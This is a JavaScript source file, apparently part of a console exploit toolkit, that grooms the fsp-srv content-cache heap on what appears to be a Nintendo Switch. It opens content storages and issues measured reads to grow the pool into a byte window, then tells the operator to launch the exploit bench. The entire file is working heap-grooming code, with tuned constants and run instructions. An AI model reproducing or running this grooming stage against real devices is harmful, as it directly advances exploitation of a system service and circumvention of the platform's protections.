/*
 * Grow the fsp-srv content-cache pool into a target window, for bench boots.
 *
 * The failing user boots enter the exploit with the pool at 34-37 blocks (0x88000-0x94000),
 * and every alias attempt then lands in the dead band (before-alias 0x18000-0x20000). The
 * veille lands at 43 blocks, above the band. This probe replaces both guesswork routes:
 * from any starting level it grows the pool in measured rounds, stops inside the window, and
 * hands the console to the paired bench.
 *
 * Growth law, measured 2026-12-04: the pool grows to fit the round's total block demand,
 * exactly. A 2x30 round demanded 70 held blocks (5 fixed + 30 reads per handle) and the
 * pool went 0x14000 -> 0x118000, 70 blocks, in one round; closing returned every block on
 * top of the grown pool. The earlier "+17 per round" reading was this same grow-to-fit
 * followed by three no-op rounds, and the first probe version overshot the window on it.
 * The probe therefore steps: each step demands only STEP_BLOCKS beyond what the pool holds,
 * smaller than the window itself, and the window check between steps is what stops it.
 *
 * The READY verdict prints the landing the bench should produce, from the constants
 * measured on 2026-12-04: the cold first attempt consumes ~28 blocks, the boot then settles
 * ~5 blocks lower, and every later attempt consumes ~23 blocks. A pool read at state S
 * therefore lands the bench at roughly S - 28, cold and stable alike, which is the
 * arithmetic the window was cut from.
 *
 * SAFETY: only cmd 200 (OpenContentStorage), GetSize, IStorage::Read and CloseHandle. No
 * writes, no invalidations, no paths, no triggers. Every handle the probe opens is closed
 * before it returns. The growth is the point and is permanent for the boot: a bench boot is
 * sacrificial, and the console needs a hard reboot before any production run.
 *
 * CAVEAT: a probe-grown pool is not guaranteed to equal an externally-grown one. The
 * sysmodules that poison user boots may hold their storage arrays open, which this probe
 * cannot reproduce; the free-list state under the same c3 may differ. The bench témoin is
 * the arbiter: its before-alias line says where this boot really lands.
 *
 * Run it with `npm run example:heap-poisoner -- --save-logs <console-ip>` after starting
 * the log receiver. It only needs the loader.
 */

import coreRuntime from "../src/core/runtime.mjs";

/* Hand-off window for the pool level, in bytes: 34-37 blocks. */
const TARGET_MIN = 0x88000;
const TARGET_MAX = 0x94000;
/*
 * Blocks one step asks for beyond what the pool holds. The step must stay at or below the
 * window width (4 blocks) so no single jump can skip it, whatever the starting level: the
 * landing grid from any free level hits every residue of a 4-wide window.
 */
const STEP_BLOCKS = 4;
/* Steps from a 1-block boot to the window: at most nine, plus margin for a stalled start. */
const GROW_MAX_STEPS = 14;
/* Held-block cost of the first read through a fresh handle, measured twice. */
const FIRST_READ_FIXED_BLOCKS = 5;
/* Blocks one storage can hold, measured: the sweep went flat at 35. */
const MAX_BLOCKS_PER_HANDLE = 35;
/*
 * Short pause after each round before the deciding read. Two transient effects can read
 * the counter low if the read comes too early: an in-flight system read holding blocks, and
 * the growth accounting itself, whose latency was never measured (the 3 s settle this
 * replaces was inherited from the measurement probe, not tuned). A low reading grows one
 * round too many and overshoots the window, which costs a whole boot, so the pause stays
 * nonzero: 500 ms covers the quiet level the sampler measured (60 s at range 0).
 */
const SETTLE_MS = 500;
/* One content-cache block. Counter 3 moves in these units on the tested build. */
const BLOCK_BYTES = 0x4000;
/* Blocks the bench consumes, measured 2026-12-04 on three boots. */
const COLD_CONSUME_BLOCKS = 28;
const STABLE_CONSUME_BLOCKS = 23;
const SETTLE_BLOCKS = 5;

const {
    allocPage,
    beginAllocationTracking,
    closeHandle,
    endAllocationTracking,
    freeTrackedAllocations,
    ipcStorageGetSize,
    ipcStorageRead,
    log,
    openContentStorageDiagnostic,
    openFspSession,
    readAllocationCounters,
    waitMs
} = coreRuntime;

const STATE_INDEX = 3;

export async function run() {
    const allocations = beginAllocationTracking();

    if (!allocations) {
        await log("Another payload is using allocation tracking.");
        return;
    }

    let session = 0;

    try {
        session = openFspSession();

        if (!session) {
            await log("Could not open an fsp-srv session.");
            return;
        }

        const countersPacket = allocPage(0x2000);
        const readBuffer = allocPage(0x1000);

        await log("HEAP-POISON: target window " + hex(TARGET_MIN) + ".." + hex(TARGET_MAX) +
            " (" + blockCount(TARGET_MIN) + "-" + blockCount(TARGET_MAX) + " blocks) · step=" + STEP_BLOCKS +
            "b · max steps=" + GROW_MAX_STEPS);

        let state = stateOf(readAllocationCounters(session, countersPacket));

        await log("HEAP-POISON: start " + hex(state) + " (" + blockCount(state) + " blocks)");

        for (let step = 1; step <= GROW_MAX_STEPS; step++) {
            if (state > TARGET_MAX) {
                await logOvershot(state);
                return;
            }

            if (state >= TARGET_MIN) {
                await logReady(state);
                return;
            }

            state = await growStep(session, countersPacket, readBuffer, step, state);
        }

        if (state >= TARGET_MIN && state <= TARGET_MAX) {
            await logReady(state);
        } else if (state > TARGET_MAX) {
            await logOvershot(state);
        } else {
            await log("HEAP-POISON: UNDERSHOT at " + hex(state) + " (" + blockCount(state) +
                " blocks) after " + GROW_MAX_STEPS + " steps; the growth stalled below the window." +
                " Hard reboot and rerun, or accept a bench landing below the band.");
        }
    } catch (error) {
        await log("Heap poisoner failed: " + String(error?.message || error));
    } finally {
        if (session) {
            closeHandle(session);
        }

        if (endAllocationTracking(allocations)) {
            freeTrackedAllocations(allocations);
        }
    }
}

/**
 * One growth step: demand a few blocks more than the pool holds, then read the counters.
 *
 * The demand is the whole mechanism: the pool grows to fit what a round holds (measured
 * 2026-12-04: a 70-block demand took the pool from 5 to 70 blocks in one round), so a step
 * that asks for `STEP_BLOCKS` beyond the current free level grows the pool by exactly that
 * much. One handle carries the demand while it fits under the per-storage cap; above the
 * cap the step splits it across two, keeping every handle under 30 reads.
 *
 * @param {number} session Root fsp-srv session handle.
 * @param {bigint} countersPacket Scratch packet for the counter reads.
 * @param {bigint} readBuffer Destination buffer for the block reads.
 * @param {number} step 1-based step number, for the log line.
 * @param {number} before Pool state the step started from, in bytes.
 * @returns {Promise<number>} Pool state after the step and its settle pause, in bytes.
 */
async function growStep(session, countersPacket, readBuffer, step, before) {
    const freeBlocks = blockCount(before);
    /* Below 6 blocks of demand the fixed first-read cost alone would read nothing. */
    const demandBlocks = Math.max(freeBlocks + STEP_BLOCKS, FIRST_READ_FIXED_BLOCKS + 1);
    const handleCount = demandBlocks <= MAX_BLOCKS_PER_HANDLE ? 1 : 2;
    const handles = [];
    let reads = 0;

    try {
        for (let index = 0; index < handleCount; index++) {
            const diagnostic = openContentStorageDiagnostic(session);

            if (!diagnostic.handle) {
                await log("HEAP-POISON: OpenContentStorage failed with result " +
                    hex(diagnostic.result) + " and transport " + hex(diagnostic.transport) +
                    "; stopping on the handles already read.");
                break;
            }

            handles.push(diagnostic.handle);

            const size = ipcStorageGetSize(diagnostic.handle);
            const storageSize = size.error === 0 ? size.size : 0;
            reads += readBlocks(diagnostic.handle, stepReads(demandBlocks, handleCount, index),
                                storageSize, readBuffer);
        }
    } finally {
        for (const handle of handles) {
            closeHandle(handle);
        }
    }

    await waitMs(SETTLE_MS);

    const after = stateOf(readAllocationCounters(session, countersPacket));

    await log("HEAP-POISON · step " + step + " · demand=" + demandBlocks + "b · reads=" + reads +
        " · c3 " + hex(before) + "→" + hex(after) + " (" + formatDelta(after - before) + ")");

    return after;
}

/**
 * Reads one handle of a step must issue so the handles together hold exactly the demand:
 * the demand minus each handle's fixed first-read cost, split as evenly as block counts allow.
 *
 * @param {number} demandBlocks Total held blocks the step asks for.
 * @param {number} handleCount Open handles carrying the demand.
 * @param {number} index 0-based position of the handle being served.
 * @returns {number} Reads this handle must issue.
 */
function stepReads(demandBlocks, handleCount, index) {
    const readsTotal = demandBlocks - FIRST_READ_FIXED_BLOCKS * handleCount;
    const base = Math.floor(readsTotal / handleCount);
    const extra = readsTotal % handleCount;

    return base + (index < extra ? 1 : 0);
}

/**
 * Read one 16-byte block per requested slot, stopping at the first offset that would leave
 * the storage. Offsets step by one block, so each read touches a distinct cached block.
 *
 * @param {number} handle IStorage handle.
 * @param {number} wanted Number of blocks to read.
 * @param {number} storageSize Reported size in bytes, or 0 when unknown.
 * @param {bigint} buffer Destination buffer.
 * @returns {number} How many reads were actually issued.
 */
function readBlocks(handle, wanted, storageSize, buffer) {
    let performed = 0;

    for (let slot = 0; slot < wanted; slot++) {
        const offset = slot * BLOCK_BYTES;

        if (storageSize > 0 && offset + 16 > storageSize) {
            break;
        }

        const read = ipcStorageRead(handle, offset, 16, buffer);

        if (!read || read.error !== 0) {
            break;
        }

        performed++;
    }

    return performed;
}

/** Print the READY verdict with the bench landing the window arithmetic predicts. */
async function logReady(state) {
    const coldBlocks = Math.max(0, blockCount(state) - COLD_CONSUME_BLOCKS);
    const stableBlocks = Math.max(0, blockCount(state) - SETTLE_BLOCKS - STABLE_CONSUME_BLOCKS);

    await log("HEAP-POISON: READY at " + hex(state) + " (" + blockCount(state) +
        " blocks) · bench landing ≈ " + coldBlocks + " blocks cold, ≈ " + stableBlocks +
        " blocks stable · launch the bench now.");
}

/** Print the OVERSHOT verdict; the pool never shrinks, so the boot is spent. */
async function logOvershot(state) {
    await log("HEAP-POISON: OVERSHOT at " + hex(state) + " (" + blockCount(state) +
        " blocks), above the window " + hex(TARGET_MAX) + "; the pool never shrinks within a boot." +
        " Hard reboot (hold power 15 s) and rerun.");
}

function stateOf(counters) {
    const value = numberAt(counters, STATE_INDEX);

    return value === null ? 0 : value;
}

function numberAt(counters, index) {
    if (!Array.isArray(counters)) {
        return null;
    }

    const value = counters[index];

    return Number.isFinite(value) ? Number(value) : null;
}

function blockCount(bytes) {
    return Math.floor(bytes / BLOCK_BYTES);
}

function hex(value) {
    if (value === null || value === undefined) {
        return "-";
    }

    const number = Number(value);
    const sign = number < 0 ? "-" : "";

    return sign + "0x" + Math.abs(number).toString(16);
}

function formatDelta(value) {
    if (value === 0) {
        return "+0";
    }

    return (value > 0 ? "+" : "-") + "0x" + Math.abs(value).toString(16);
}
